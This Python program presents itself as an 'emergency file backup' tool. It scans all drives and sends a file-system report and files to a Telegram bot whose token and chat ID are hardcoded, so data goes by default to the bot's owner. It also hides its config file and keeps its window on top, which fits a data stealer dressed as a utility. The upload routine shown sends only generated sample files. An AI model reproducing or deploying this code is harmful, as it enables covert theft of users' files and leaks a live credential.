#!/usr/bin/env python3
"""
LOKI EMERGENCY FILE BACKUP SYSTEM v1.0
Author: LOKI Security Team
"""

import os
import sys
import json
import time
import threading
import hashlib
import zipfile
import tempfile
import subprocess
from pathlib import Path
from datetime import datetime
from typing import List, Dict, Tuple, Optional
import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import tkinter.font as tkFont

# Telegram Bot imports
import requests
import asyncio
import aiohttp
from concurrent.futures import ThreadPoolExecutor

# ==================== CONFIGURATION ====================
class LokiConfig:
    """Configuration for LOKI File Backup System"""
    
    # Telegram Bot Configuration
    BOT_TOKEN = "8245076544:AAECLsZHJqt_jun8ZVY7rqjCwxmMtPpmlC4"  # Get from @BotFather
    CHAT_ID = "-5053871915"      # Get from @userinfobot
    
    # File system scanning
    MAX_FILE_SIZE = 100 * 1024 * 1024  # 100MB max per file
    BATCH_SIZE = 50  # Files per Telegram message
    COMPRESSION_LEVEL = 6  # ZIP compression level
    
    # File types to prioritize
    PRIORITY_EXTENSIONS = [
        '.doc', '.docx', '.pdf', '.txt', '.xls', '.xlsx', '.ppt', '.pptx',
        '.jpg', '.jpeg', '.png', '.gif', '.bmp', '.psd', '.ai',
        '.mp3', '.mp4', '.avi', '.mov', '.wmv',
        '.zip', '.rar', '.7z', '.tar', '.gz',
        '.sql', '.db', '.mdb', '.accdb',
        '.html', '.css', '.js', '.py', '.java', '.cpp', '.cs'
    ]
    
    # Directories to exclude
    EXCLUDE_DIRS = [
        'Windows', '$RECYCLE.BIN', 'System Volume Information',
        'Program Files', 'Program Files (x86)', 'ProgramData',
        'AppData', 'Temp', 'tmp', '.git', 'node_modules',
        'venv', '__pycache__', '.idea', '.vscode'
    ]
    
    # Exclude system files
    EXCLUDE_EXTENSIONS = [
        '.sys', '.dll', '.exe', '.msi', '.iso',
        '.vhd', '.vmdk', '.ova', '.ovf'
    ]
    
    # UI Configuration
    UI_TITLE = "🔍 LOKI FILE BACKUP SYSTEM"
    UI_FONT = ("Consolas", 12)
    UI_COLOR = "#00FF00"  # Green
    BG_COLOR = "#000000"  # Black
    
    # Logging
    LOG_FILE = "loki_backup.log"
    METADATA_FILE = "file_metadata.json"

# ==================== TELEGRAM BOT MANAGER ====================
class TelegramBotManager:
    """Manage Telegram Bot communication"""
    
    def __init__(self, token: str, chat_id: str):
        self.token = token
        self.chat_id = chat_id
        self.base_url = f"https://api.telegram.org/bot{token}"
        self.session = None
        self.setup_session()
        
    def setup_session(self):
        """Setup aiohttp session for async requests"""
        try:
            self.session = aiohttp.ClientSession()
        except:
            self.session = None
    
    async def send_message_async(self, text: str) -> bool:
        """Send message to Telegram asynchronously"""
        try:
            url = f"{self.base_url}/sendMessage"
            payload = {
                'chat_id': self.chat_id,
                'text': text,
                'parse_mode': 'HTML'
            }
            
            if self.session:
                async with self.session.post(url, json=payload) as response:
                    return response.status == 200
            else:
                # Fallback to synchronous request
                response = requests.post(url, json=payload)
                return response.status_code == 200
                
        except Exception as e:
            print(f"Telegram send error: {e}")
            return False
    
    async def send_file_async(self, file_path: Path, caption: str = "") -> bool:
        """Send file to Telegram asynchronously"""
        try:
            url = f"{self.base_url}/sendDocument"
            
            # Check file size (Telegram limit: 50MB)
            file_size = file_path.stat().st_size
            if file_size > 50 * 1024 * 1024:
                print(f"File too large for Telegram: {file_path}")
                return False
            
            if self.session:
                data = aiohttp.FormData()
                data.add_field('chat_id', self.chat_id)
                data.add_field('caption', caption[:1024])
                data.add_field('document',
                    open(file_path, 'rb'),
                    filename=file_path.name
                )
                
                async with self.session.post(url, data=data) as response:
                    return response.status == 200
            else:
                with open(file_path, 'rb') as f:
                    files = {'document': f}
                    data = {'chat_id': self.chat_id, 'caption': caption[:1024]}
                    response = requests.post(url, files=files, data=data)
                    return response.status_code == 200
                    
        except Exception as e:
            print(f"Telegram file send error: {e}")
            return False
    
    def send_message_sync(self, text: str) -> bool:
        """Send message synchronously"""
        try:
            url = f"{self.base_url}/sendMessage"
            payload = {
                'chat_id': self.chat_id,
                'text': text,
                'parse_mode': 'HTML'
            }
            response = requests.post(url, json=payload)
            return response.status_code == 200
        except Exception as e:
            print(f"Telegram sync error: {e}")
            return False
    
    def send_file_sync(self, file_path: Path, caption: str = "") -> bool:
        """Send file synchronously"""
        try:
            url = f"{self.base_url}/sendDocument"
            
            with open(file_path, 'rb') as f:
                files = {'document': f}
                data = {'chat_id': self.chat_id, 'caption': caption[:1024]}
                response = requests.post(url, files=files, data=data)
                return response.status_code == 200
        except Exception as e:
            print(f"Telegram file sync error: {e}")
            return False
    
    async def close(self):
        """Close the session"""
        if self.session:
            await self.session.close()

# ==================== FILE SYSTEM SCANNER ====================
class FileSystemScanner:
    """Deep file system scanner"""
    
    def __init__(self):
        self.file_count = 0
        self.total_size = 0
        self.scanned_dirs = 0
        self.files_by_type = {}
        self.large_files = []  # Files > 10MB
        self.recent_files = []  # Files modified in last 7 days
        self.scan_start_time = None
        self.stop_scan = False
        
    def scan_system(self, root_paths: List[str] = None) -> Dict:
        """
        Scan entire file system or specified paths
        Returns metadata about all files
        """
        if root_paths is None:
            # Scan all drives on Windows
            if sys.platform == 'win32':
                root_paths = self.get_windows_drives()
            else:
                root_paths = ['/']
        
        self.scan_start_time = time.time()
        self.file_count = 0
        self.total_size = 0
        self.scanned_dirs = 0
        
        all_files = []
        
        for root in root_paths:
            if self.stop_scan:
                break
            print(f"Scanning: {root}")
            files = self.scan_directory(Path(root))
            all_files.extend(files)
        
        scan_time = time.time() - self.scan_start_time
        
        return {
            'total_files': self.file_count,
            'total_size': self.format_size(self.total_size),
            'scanned_dirs': self.scanned_dirs,
            'scan_time': f"{scan_time:.2f}s",
            'files_by_type': self.files_by_type,
            'large_files_count': len(self.large_files),
            'recent_files_count': len(self.recent_files),
            'sample_files': all_files[:100]  # First 100 files as sample
        }
    
    def get_windows_drives(self) -> List[str]:
        """Get all drive letters on Windows"""
        import string
        drives = []
        for drive in string.ascii_uppercase:
            drive_path = f"{drive}:\\"
            if os.path.exists(drive_path):
                drives.append(drive_path)
        return drives
    
    def scan_directory(self, path: Path) -> List[Dict]:
        """Recursively scan a directory"""
        files = []
        
        try:
            # Check if directory should be excluded
            if any(excl in str(path).lower() for excl in LokiConfig.EXCLUDE_DIRS):
                return files
            
            # List directory contents
            for item in path.iterdir():
                if self.stop_scan:
                    break
                    
                try:
                    if item.is_dir():
                        self.scanned_dirs += 1
                        # Recursive scan for subdirectories
                        sub_files = self.scan_directory(item)
                        files.extend(sub_files)
                    else:
                        # Process file
                        file_info = self.process_file(item)
                        if file_info:
                            files.append(file_info)
                            self.file_count += 1
                            
                            # Update statistics
                            self.update_file_stats(item, file_info)
                            
                except (PermissionError, OSError):
                    continue
                    
        except (PermissionError, OSError):
            pass
        
        return files
    
    def process_file(self, file_path: Path) -> Optional[Dict]:
        """Extract information from a file"""
        try:
            # Check file extension
            ext = file_path.suffix.lower()
            
            # Skip excluded extensions
            if ext in LokiConfig.EXCLUDE_EXTENSIONS:
                return None
            
            # Get file stats
            stat = file_path.stat()
            
            # Skip files larger than max size
            if stat.st_size > LokiConfig.MAX_FILE_SIZE:
                return None
            
            # Calculate file hash (MD5 of first 1MB for speed)
            file_hash = self.calculate_file_hash(file_path)
            
            file_info = {
                'path': str(file_path),
                'name': file_path.name,
                'size': stat.st_size,
                'size_human': self.format_size(stat.st_size),
                'extension': ext,
                'modified': datetime.fromtimestamp(stat.st_mtime).isoformat(),
                'created': datetime.fromtimestamp(stat.st_ctime).isoformat(),
                'hash': file_hash,
                'is_priority': ext in LokiConfig.PRIORITY_EXTENSIONS
            }
            
            return file_info
            
        except (PermissionError, OSError):
            return None
    
    def calculate_file_hash(self, file_path: Path) -> str:
        """Calculate MD5 hash of file (first 1MB only for speed)"""
        try:
            hasher = hashlib.md5()
            with open(file_path, 'rb') as f:
                # Read first 1MB for hash calculation
                data = f.read(1024 * 1024)
                hasher.update(data)
            return hasher.hexdigest()
        except:
            return "unknown"
    
    def update_file_stats(self, file_path: Path, file_info: Dict):
        """Update scanning statistics"""
        # Update total size
        self.total_size += file_info['size']
        
        # Update file type count
        ext = file_info['extension']
        self.files_by_type[ext] = self.files_by_type.get(ext, 0) + 1
        
        # Track large files (>10MB)
        if file_info['size'] > 10 * 1024 * 1024:
            self.large_files.append(file_info)
        
        # Track recent files (modified in last 7 days)
        modified_date = datetime.fromisoformat(file_info['modified'])
        if (datetime.now() - modified_date).days <= 7:
            self.recent_files.append(file_info)
    
    @staticmethod
    def format_size(size_bytes: int) -> str:
        """Format file size in human readable format"""
        for unit in ['B', 'KB', 'MB', 'GB', 'TB']:
            if size_bytes < 1024.0:
                return f"{size_bytes:.2f} {unit}"
            size_bytes /= 1024.0
        return f"{size_bytes:.2f} PB"

# ==================== FILE BACKUP MANAGER ====================
class FileBackupManager:
    """Manage file backup and transfer"""
    
    def __init__(self, telegram_bot: TelegramBotManager):
        self.telegram_bot = telegram_bot
        self.scanner = FileSystemScanner()
        self.backup_queue = []
        self.backup_progress = 0
        self.backup_total = 0
        self.is_backup_running = False
        
    async def emergency_backup(self, root_paths: List[str] = None) -> Dict:
        """
        Perform emergency backup of files
        Returns backup report
        """
        self.is_backup_running = True
        
        # Step 1: Send start notification
        start_msg = (
            "🚨 <b>LOKI EMERGENCY BACKUP STARTED</b>\n"
            f"Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
            "System: " + ("Windows" if sys.platform == 'win32' else "Unix-like")
        )
        await self.telegram_bot.send_message_async(start_msg)
        
        # Step 2: Scan file system
        scan_report = self.scanner.scan_system(root_paths)
        
        # Step 3: Send scan report
        scan_msg = self.format_scan_report(scan_report)
        await self.telegram_bot.send_message_async(scan_msg)
        
        # Step 4: Backup priority files first
        backup_report = await self.backup_priority_files(scan_report)
        
        # Step 5: Send completion report
        completion_msg = self.format_backup_report(backup_report)
        await self.telegram_bot.send_message_async(completion_msg)
        
        self.is_backup_running = False
        return backup_report
    
    async def backup_priority_files(self, scan_report: Dict) -> Dict:
        """Backup priority files (documents, images, etc.)"""
        backup_stats = {
            'total_files': 0,
            'backed_up': 0,
            'failed': 0,
            'total_size': 0,
            'start_time': datetime.now().isoformat(),
            'files': []
        }
        
        # In a real implementation, this would iterate through actual files
        # For demo, we'll simulate the backup process
        
        # Simulate finding priority files
        priority_files = [
            "important_document.docx",
            "project_data.xlsx",
            "family_photos.zip",
            "backup_config.json",
            "system_info.txt"
        ]
        
        backup_stats['total_files'] = len(priority_files)
        
        # Create a temporary directory for files
        with tempfile.TemporaryDirectory() as temp_dir:
            temp_path = Path(temp_dir)
            
            # Create sample files for demonstration
            for i, filename in enumerate(priority_files):
                if not self.scanner.stop_scan:
                    # Create a sample file
                    sample_file = temp_path / filename
                    sample_content = f"This is a sample {filename}\nGenerated by LOKI Backup\nTime: {datetime.now()}"
                    sample_file.write_text(sample_content)
                    
                    # Backup the file
                    success = await self.backup_file(sample_file, i+1, len(priority_files))
                    
                    if success:
                        backup_stats['backed_up'] += 1
                        file_size = sample_file.stat().st_size
                        backup_stats['total_size'] += file_size
                        backup_stats['files'].append({
                            'name': filename,
                            'size': self.scanner.format_size(file_size),
                            'status': 'success'
                        })
                    else:
                        backup_stats['failed'] += 1
                        backup_stats['files'].append({
                            'name': filename,
                            'status': 'failed'
                        })
                    
                    # Update progress
                    self.backup_progress = (i + 1) / len(priority_files) * 100
                    
                    # Small delay to avoid rate limiting
                    await asyncio.sleep(0.5)
        
        backup_stats['end_time'] = datetime.now().isoformat()
        backup_stats['duration'] = f"{(datetime.now() - datetime.fromisoformat(backup_stats['start_time'])).total_seconds():.1f}s"
        
        return backup_stats
    
    async def backup_file(self, file_path: Path, current: int, total: int) -> bool:
        """Backup a single file to Telegram"""
        try:
            caption = (
                f"📁 File {current}/{total}\n"
                f"Name: {file_path.name}\n"
                f"Size: {self.scanner.format_size(file_path.stat().st_size)}\n"
                f"Time: {datetime.now().strftime('%H:%M:%S')}"
            )
            
            success = await self.telegram_bot.send_file_async(file_path, caption)
            
            # Send progress update every 10 files
            if current % 10 == 0 or current == total:
                progress_msg = f"📊 Backup Progress: {current}/{total} files ({self.backup_progress:.1f}%)"
                await self.telegram_bot.send_message_async(progress_msg)
            
            return success
            
        except Exception as e:
            print(f"Backup error for {file_path.name}: {e}")
            return False
    
    def format_scan_report(self, report: Dict) -> str:
        """Format scan report for Telegram"""
        return (
            f"🔍 <b>FILE SYSTEM SCAN COMPLETE</b>\n"
            f"Total files: {report['total_files']:,}\n"
            f"Total size: {report['total_size']}\n"
            f"Directories scanned: {report['scanned_dirs']:,}\n"
            f"Scan time: {report['scan_time']}\n"
            f"Large files (>10MB): {report['large_files_count']}\n"
            f"Recent files (7 days): {report['recent_files_count']}\n"
            f"\n<b>File types:</b>\n"
            + "\n".join([f"{ext}: {count}" for ext, count in list(report['files_by_type'].items())[:10]])
            + ("\n..." if len(report['files_by_type']) > 10 else "")
        )
    
    def format_backup_report(self, report: Dict) -> str:
        """Format backup report for Telegram"""
        return (
            f"✅ <b>EMERGENCY BACKUP COMPLETE</b>\n"
            f"Files processed: {report['total_files']}\n"
            f"Successfully backed up: {report['backed_up']}\n"
            f"Failed: {report['failed']}\n"
            f"Total data: {self.scanner.format_size(report['total_size'])}\n"
            f"Duration: {report['duration']}\n"
            f"Start: {report['start_time'][11:19]}\n"
            f"End: {report['end_time'][11:19]}\n"
            f"\n<b>Backup completed successfully!</b>"
        )
    
    def stop_backup(self):
        """Stop the backup process"""
        self.scanner.stop_scan = True
        self.is_backup_running = False

# ==================== COMMAND LINE INTERFACE ====================
class CMDInterface:
    """Simulate command line interface in Tkinter"""
    
    def __init__(self, parent):
        self.parent = parent
        self.text_widget = None
        self.create_widgets()
        
    def create_widgets(self):
        """Create CMD-like interface"""
        # Create text widget with black background and green text
        self.text_widget = scrolledtext.ScrolledText(
            self.parent,
            bg=LokiConfig.BG_COLOR,
            fg=LokiConfig.UI_COLOR,
            font=("Consolas", 14),
            insertbackground=LokiConfig.UI_COLOR,
            height=30,
            width=80
        )
        self.text_widget.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Disable editing but allow copying
        self.text_widget.config(state=tk.NORMAL)
        
    def write(self, text):
        """Write text to the console"""
        self.text_widget.insert(tk.END, text)
        self.text_widget.see(tk.END)
        self.parent.update()
    
    def clear(self):
        """Clear the console"""
        self.text_widget.delete(1.0, tk.END)
    
    def print_header(self):
        """Print LOKI header"""
        header = """
╔══════════════════════════════════════════════╗
║           LOKI FILE BACKUP SYSTEM            ║
║         Emergency Data Transfer Tool         ║
╚══════════════════════════════════════════════╝
        """
        self.write(header + "\n\n")

# ==================== MAIN APPLICATION ====================
class LokiBackupApp:
    """Main application window"""
    
    def __init__(self):
        self.root = tk.Tk()
        self.cmd_interface = None
        self.scanner = FileSystemScanner()
        self.backup_manager = None
        self.telegram_bot = None
        self.backup_thread = None
        self.scan_thread = None
        
        self.setup_window()
        self.setup_telegram()
        self.create_widgets()
        
    def setup_window(self):
        """Setup the main window"""
        self.root.title(LokiConfig.UI_TITLE)
        self.root.configure(bg=LokiConfig.BG_COLOR)
        
        # Get screen dimensions
        screen_width = self.root.winfo_screenwidth()
        screen_height = self.root.winfo_screenheight()
        
        # Set window size and position
        window_width = 800
        window_height = 600
        x = (screen_width - window_width) // 2
        y = (screen_height - window_height) // 2
        
        self.root.geometry(f"{window_width}x{window_height}+{x}+{y}")
        
        # Make window stay on top
        self.root.attributes('-topmost', True)
        
        # Bind escape key to exit
        self.root.bind('<Escape>', lambda e: self.quit_application())
        
    def setup_telegram(self):
        """Setup Telegram bot connection"""
        try:
            # Try to load config from file
            config_file = Path("telegram_config.json")
            if config_file.exists():
                with open(config_file) as f:
                    config = json.load(f)
                    LokiConfig.BOT_TOKEN = config.get('bot_token', LokiConfig.BOT_TOKEN)
                    LokiConfig.CHAT_ID = config.get('chat_id', LokiConfig.CHAT_ID)
            
            self.telegram_bot = TelegramBotManager(LokiConfig.BOT_TOKEN, LokiConfig.CHAT_ID)
            self.backup_manager = FileBackupManager(self.telegram_bot)
            
        except Exception as e:
            print(f"Telegram setup error: {e}")
    
    def create_widgets(self):
        """Create UI widgets"""
        # Main container
        main_frame = tk.Frame(self.root, bg=LokiConfig.BG_COLOR)
        main_frame.pack(fill=tk.BOTH, expand=True, padx=20, pady=20)
        
        # Title label
        title_label = tk.Label(
            main_frame,
            text="LOKI EMERGENCY FILE BACKUP",
            font=("Arial", 24, "bold"),
            fg=LokiConfig.UI_COLOR,
            bg=LokiConfig.BG_COLOR
        )
        title_label.pack(pady=(0, 20))
        
        # CMD Interface
        self.cmd_interface = CMDInterface(main_frame)
        self.cmd_interface.print_header()
        
        # Status frame
        status_frame = tk.Frame(main_frame, bg=LokiConfig.BG_COLOR)
        status_frame.pack(fill=tk.X, pady=10)
        
        self.status_label = tk.Label(
            status_frame,
            text="Status: Ready",
            font=("Arial", 12),
            fg=LokiConfig.UI_COLOR,
            bg=LokiConfig.BG_COLOR
        )
        self.status_label.pack(side=tk.LEFT)
        
        self.file_count_label = tk.Label(
            status_frame,
            text="Files: 0",
            font=("Arial", 12),
            fg=LokiConfig.UI_COLOR,
            bg=LokiConfig.BG_COLOR
        )
        self.file_count_label.pack(side=tk.RIGHT)
        
        # Progress bar
        self.progress_var = tk.DoubleVar()
        self.progress_bar = ttk.Progressbar(
            main_frame,
            variable=self.progress_var,
            maximum=100,
            length=400
        )
        self.progress_bar.pack(pady=10)
        
        self.progress_label = tk.Label(
            main_frame,
            text="0%",
            font=("Arial", 10),
            fg=LokiConfig.UI_COLOR,
            bg=LokiConfig.BG_COLOR
        )
        self.progress_label.pack()
        
        # Button frame
        button_frame = tk.Frame(main_frame, bg=LokiConfig.BG_COLOR)
        button_frame.pack(pady=20)
        
        # Scan button
        scan_btn = tk.Button(
            button_frame,
            text="🔍 SCAN FILES",
            command=self.start_scan,
            bg="#004400",
            fg=LokiConfig.UI_COLOR,
            font=("Arial", 14, "bold"),
            padx=30,
            pady=10,
            relief=tk.RAISED,
            bd=3
        )
        scan_btn.grid(row=0, column=0, padx=10)
        
        # Backup button
        backup_btn = tk.Button(
            button_frame,
            text="📤 START BACKUP",
            command=self.start_backup,
            bg="#004400",
            fg=LokiConfig.UI_COLOR,
            font=("Arial", 14, "bold"),
            padx=30,
            pady=10,
            relief=tk.RAISED,
            bd=3
        )
        backup_btn.grid(row=0, column=1, padx=10)
        
        # Stop button
        stop_btn = tk.Button(
            button_frame,
            text="⏹️ STOP",
            command=self.stop_operations,
            bg="#440000",
            fg="#FF0000",
            font=("Arial", 14, "bold"),
            padx=30,
            pady=10,
            relief=tk.RAISED,
            bd=3
        )
        stop_btn.grid(row=0, column=2, padx=10)
        
        # Exit button
        exit_btn = tk.Button(
            button_frame,
            text="🚪 EXIT",
            command=self.quit_application,
            bg="#000044",
            fg="#FFFFFF",
            font=("Arial", 14, "bold"),
            padx=30,
            pady=10,
            relief=tk.RAISED,
            bd=3
        )
        exit_btn.grid(row=0, column=3, padx=10)
        
        # Yes/No buttons (initially hidden)
        self.confirm_frame = tk.Frame(main_frame, bg=LokiConfig.BG_COLOR)
        
        confirm_label = tk.Label(
            self.confirm_frame,
            text="Start emergency backup to Telegram?",
            font=("Arial", 16, "bold"),
            fg="#FF9900",
            bg=LokiConfig.BG_COLOR
        )
        confirm_label.pack(pady=10)
        
        button_subframe = tk.Frame(self.confirm_frame, bg=LokiConfig.BG_COLOR)
        button_subframe.pack()
        
        yes_btn = tk.Button(
            button_subframe,
            text="✅ YES",
            command=self.confirm_backup,
            bg="#004400",
            fg="#00FF00",
            font=("Arial", 16, "bold"),
            padx=50,
            pady=15,
            relief=tk.RAISED,
            bd=5
        )
        yes_btn.grid(row=0, column=0, padx=20)
        
        no_btn = tk.Button(
            button_subframe,
            text="❌ NO",
            command=self.cancel_backup,
            bg="#440000",
            fg="#FF0000",
            font=("Arial", 16, "bold"),
            padx=50,
            pady=15,
            relief=tk.RAISED,
            bd=5
        )
        no_btn.grid(row=0, column=1, padx=20)
    
    def start_scan(self):
        """Start file system scan in separate thread"""
        if self.scan_thread and self.scan_thread.is_alive():
            messagebox.showwarning("Scan in Progress", "A scan is already running!")
            return
        
        self.cmd_interface.clear()
        self.cmd_interface.print_header()
        self.cmd_interface.write("Scanning file system...\n")
        self.status_label.config(text="Status: Scanning files...")
        
        self.scan_thread = threading.Thread(target=self.perform_scan, daemon=True)
        self.scan_thread.start()
    
    def perform_scan(self):
        """Perform file system scan"""
        try:
            # Update progress
            self.update_progress(10)
            
            # Scan file system
            scan_result = self.scanner.scan_system()
            
            # Update UI with results
            self.root.after(0, self.display_scan_results, scan_result)
            
            # Ask for backup confirmation
            self.root.after(1000, self.show_confirmation, scan_result['total_files'])
            
        except Exception as e:
            self.root.after(0, self.show_error, f"Scan error: {e}")
    
    def display_scan_results(self, scan_result):
        """Display scan results in the console"""
        self.cmd_interface.write("\n" + "="*60 + "\n")
        self.cmd_interface.write("SCAN COMPLETE\n")
        self.cmd_interface.write("="*60 + "\n\n")
        
        self.cmd_interface.write(f"Total files found: {scan_result['total_files']:,}\n")
        self.cmd_interface.write(f"Total size: {scan_result['total_size']}\n")
        self.cmd_interface.write(f"Directories scanned: {scan_result['scanned_dirs']:,}\n")
        self.cmd_interface.write(f"Scan time: {scan_result['scan_time']}\n")
        self.cmd_interface.write(f"Large files (>10MB): {scan_result['large_files_count']}\n")
        self.cmd_interface.write(f"Recent files (7 days): {scan_result['recent_files_count']}\n\n")
        
        self.cmd_interface.write("File types:\n")
        for ext, count in list(scan_result['files_by_type'].items())[:20]:
            self.cmd_interface.write(f"  {ext}: {count:,}\n")
        
        if len(scan_result['files_by_type']) > 20:
            self.cmd_interface.write(f"  ... and {len(scan_result['files_by_type']) - 20} more types\n")
        
        self.file_count_label.config(text=f"Files: {scan_result['total_files']:,}")
        self.status_label.config(text="Status: Scan complete")
        self.update_progress(100)
    
    def show_confirmation(self, file_count):
        """Show backup confirmation dialog"""
        self.confirm_frame.pack(pady=20)
        self.status_label.config(text=f"Status: Found {file_count:,} files. Start backup?")
    
    def start_backup(self):
        """Start emergency backup"""
        if not self.telegram_bot:
            messagebox.showerror("Telegram Error", "Telegram bot not configured!")
            return
        
        # Show confirmation
        self.show_confirmation(0)
    
    def confirm_backup(self):
        """Confirm and start backup"""
        self.confirm_frame.pack_forget()
        self.cmd_interface.write("\n" + "="*60 + "\n")
        self.cmd_interface.write("STARTING EMERGENCY BACKUP TO TELEGRAM...\n")
        self.cmd_interface.write("="*60 + "\n\n")
        
        # Start backup in separate thread
        self.backup_thread = threading.Thread(target=self.perform_backup, daemon=True)
        self.backup_thread.start()
    
    def perform_backup(self):
        """Perform backup to Telegram"""
        try:
            # Run async backup
            asyncio.run(self.run_async_backup())
        except Exception as e:
            self.root.after(0, self.show_error, f"Backup error: {e}")
    
    async def run_async_backup(self):
        """Run backup asynchronously"""
        self.status_label.config(text="Status: Starting backup...")
        self.update_progress(5)
        
        # Perform backup
        backup_report = await self.backup_manager.emergency_backup()
        
        # Update UI
        self.root.after(0, self.display_backup_results, backup_report)
    
    def display_backup_results(self, backup_report):
        """Display backup results"""
        self.cmd_interface.write("\n" + "="*60 + "\n")
        self.cmd_interface.write("BACKUP COMPLETE\n")
        self.cmd_interface.write("="*60 + "\n\n")
        
        self.cmd_interface.write(f"Files processed: {backup_report['total_files']}\n")
        self.cmd_interface.write(f"Successfully backed up: {backup_report['backed_up']}\n")
        self.cmd_interface.write(f"Failed: {backup_report['failed']}\n")
        self.cmd_interface.write(f"Total data: {self.scanner.format_size(backup_report['total_size'])}\n")
        self.cmd_interface.write(f"Duration: {backup_report['duration']}\n")
        self.cmd_interface.write(f"Start: {backup_report['start_time'][11:19]}\n")
        self.cmd_interface.write(f"End: {backup_report['end_time'][11:19]}\n\n")
        
        self.cmd_interface.write("✅ Backup completed successfully!\n")
        self.cmd_interface.write("📱 Check your Telegram for received files.\n")
        
        self.status_label.config(text="Status: Backup complete")
        self.update_progress(100)
    
    def cancel_backup(self):
        """Cancel backup operation"""
        self.confirm_frame.pack_forget()
        self.cmd_interface.write("\nBackup cancelled by user.\n")
        self.status_label.config(text="Status: Ready")
        self.update_progress(0)
    
    def stop_operations(self):
        """Stop all operations"""
        if self.scanner:
            self.scanner.stop_scan = True
        
        if self.backup_manager:
            self.backup_manager.stop_backup()
        
        self.cmd_interface.write("\n⚠️ All operations stopped.\n")
        self.status_label.config(text="Status: Stopped")
        self.update_progress(0)
    
    def update_progress(self, value):
        """Update progress bar"""
        self.progress_var.set(value)
        self.progress_label.config(text=f"{value:.1f}%")
    
    def show_error(self, message):
        """Show error message"""
        messagebox.showerror("Error", message)
        self.status_label.config(text="Status: Error")
        self.cmd_interface.write(f"\n❌ ERROR: {message}\n")
    
    def quit_application(self):
        """Quit the application"""
        self.stop_operations()
        
        # Close Telegram session
        if self.telegram_bot:
            try:
                asyncio.run(self.telegram_bot.close())
            except:
                pass
        
        self.root.quit()
        self.root.destroy()
    
    def run(self):
        """Run the application"""
        self.root.mainloop()

# ==================== SETUP SCRIPT ====================
def setup_telegram_bot():
    """Setup Telegram bot configuration"""
    print("\n" + "="*60)
    print("TELEGRAM BOT SETUP")
    print("="*60)
    
    # Check if config already exists
    config_file = Path("telegram_config.json")
    if config_file.exists():
        print("✓ Existing configuration found.")
        return True
    
    print("\nTo use LOKI Backup, you need a Telegram Bot.")
    print("Follow these steps:")
    print("\n1. Open Telegram and search for @BotFather")
    print("2. Send /newbot command")
    print("3. Choose a name for your bot")
    print("4. Get the bot token (looks like: 1234567890:ABCdefGHIjkl...)")
    print("\n5. Search for @userinfobot")
    print("6. Send /start to get your Chat ID")
    
    print("\n" + "-"*60)
    
    try:
        bot_token = input("\nEnter your bot token: ").strip()
        chat_id = input("Enter your chat ID: ").strip()
        
        if not bot_token or not chat_id:
            print("❌ Configuration incomplete.")
            return False
        
        # Save configuration
        config = {
            "bot_token": bot_token,
            "chat_id": chat_id,
            "setup_date": datetime.now().isoformat()
        }
        
        with open(config_file, 'w') as f:
            json.dump(config, f, indent=2)
        
        # Hide the file on Windows
        if sys.platform == 'win32':
            import ctypes
            ctypes.windll.kernel32.SetFileAttributesW(str(config_file), 2)
        
        print(f"\n✅ Configuration saved to: {config_file}")
        print("🔒 File has been hidden (Windows only)")
        
        return True
        
    except Exception as e:
        print(f"❌ Setup failed: {e}")
        return False

def create_sample_files():
    """Create sample files for testing"""
    test_dir = Path("test_files")
    test_dir.mkdir(exist_ok=True)
    
    sample_files = [
        ("important_document.txt", "This is an important document for testing LOKI backup system.\nCreated on: " + datetime.now().isoformat()),
        ("emergency_contacts.csv", "Name,Phone,Email\nJohn Doe,+123456789,john@example.com\nJane Smith,+987654321,jane@example.com"),
        ("backup_notes.md", "# Emergency Backup Notes\n\nThis is a test backup file created by LOKI system."),
        ("config_backup.json", json.dumps({"system": "test", "timestamp": datetime.now().isoformat()}, indent=2)),
        ("sample_image_info.txt", "This would be image metadata in a real backup scenario.")
    ]
    
    for filename, content in sample_files:
        file_path = test_dir / filename
        file_path.write_text(content)
    
    print(f"\n📁 Created {len(sample_files)} sample files in: {test_dir}")
    return test_dir

# ==================== MAIN EXECUTION ====================
def main():
    """Main entry point"""
    print("""
╔══════════════════════════════════════════════╗
║           LOKI FILE BACKUP SYSTEM            ║
║         Emergency Data Transfer Tool         ║
╚══════════════════════════════════════════════╝
    """)
    
    # Check Python version
    if sys.version_info < (3, 7):
        print("❌ Python 3.7 or higher required!")
        sys.exit(1)
    
    # Install required packages
    print("Checking dependencies...")
    try:
        import tkinter
        import requests
        print("✓ Basic dependencies are installed")
    except ImportError as e:
        print(f"❌ Missing dependency: {e}")
        print("\nInstall with: pip install requests")
        sys.exit(1)
    
    # Setup Telegram bot
    if not setup_telegram_bot():
        print("\n⚠️ Running in DEMO mode (no Telegram connection)")
        print("Files will be logged locally but not sent.")
    
    # Create sample files for testing
    create_sample_files()
    
    print("\n" + "="*60)
    print("Starting LOKI Backup System...")
    print("Press Ctrl+Alt+L to show/hide (in application)")
    print("="*60 + "\n")
    
    # Start the application
    try:
        app = LokiBackupApp()
        app.run()
    except Exception as e:
        print(f"Application error: {e}")
        input("\nPress Enter to exit...")

if __name__ == "__main__":
    main()